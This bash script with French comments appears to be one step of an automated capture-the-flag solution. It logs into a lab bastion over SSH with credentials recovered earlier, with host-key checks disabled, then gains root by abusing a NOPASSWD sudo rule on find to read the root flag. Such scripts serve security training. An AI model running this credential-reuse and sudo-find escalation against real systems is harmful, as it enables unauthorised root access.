#!/usr/bin/env bash
# Etape 4 : SSH avec les identifiants du paquet (flag 2) puis privesc via
# sudo find NOPASSWD (flag 3).
set -euo pipefail
cd "$(dirname "$0")"
. ./lib.sh
charger

[ -n "${DEPLOY_USER:-}" ] && [ -n "${DEPLOY_PASS:-}" ] \
  || die "identifiants inconnus : lancer d'abord 03_exploit_web.sh (ou definir DEPLOY_USER/DEPLOY_PASS)"

bastion() {
  sshpass -p "$DEPLOY_PASS" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    -o LogLevel=ERROR "$DEPLOY_USER@$BASTION" "$@"
}

titre "Connexion SSH au bastion $BASTION ($DEPLOY_USER)"
FLAG2="$(bastion 'cat ~/flag.txt' | grep -o 'flag{[^}]*}')" || die "flag 2 introuvable"
flag "Flag 2 (bastion) : $FLAG2"
sauver FLAG2 "$FLAG2"

titre "Elevation de privileges via sudo find"
FLAG3="$(bastion 'sudo find /root -maxdepth 1 -name flag -exec cat {} \;' | grep -o 'flag{[^}]*}')" \
  || die "flag 3 introuvable"
flag "Flag 3 (root) : $FLAG3"
sauver FLAG3 "$FLAG3"
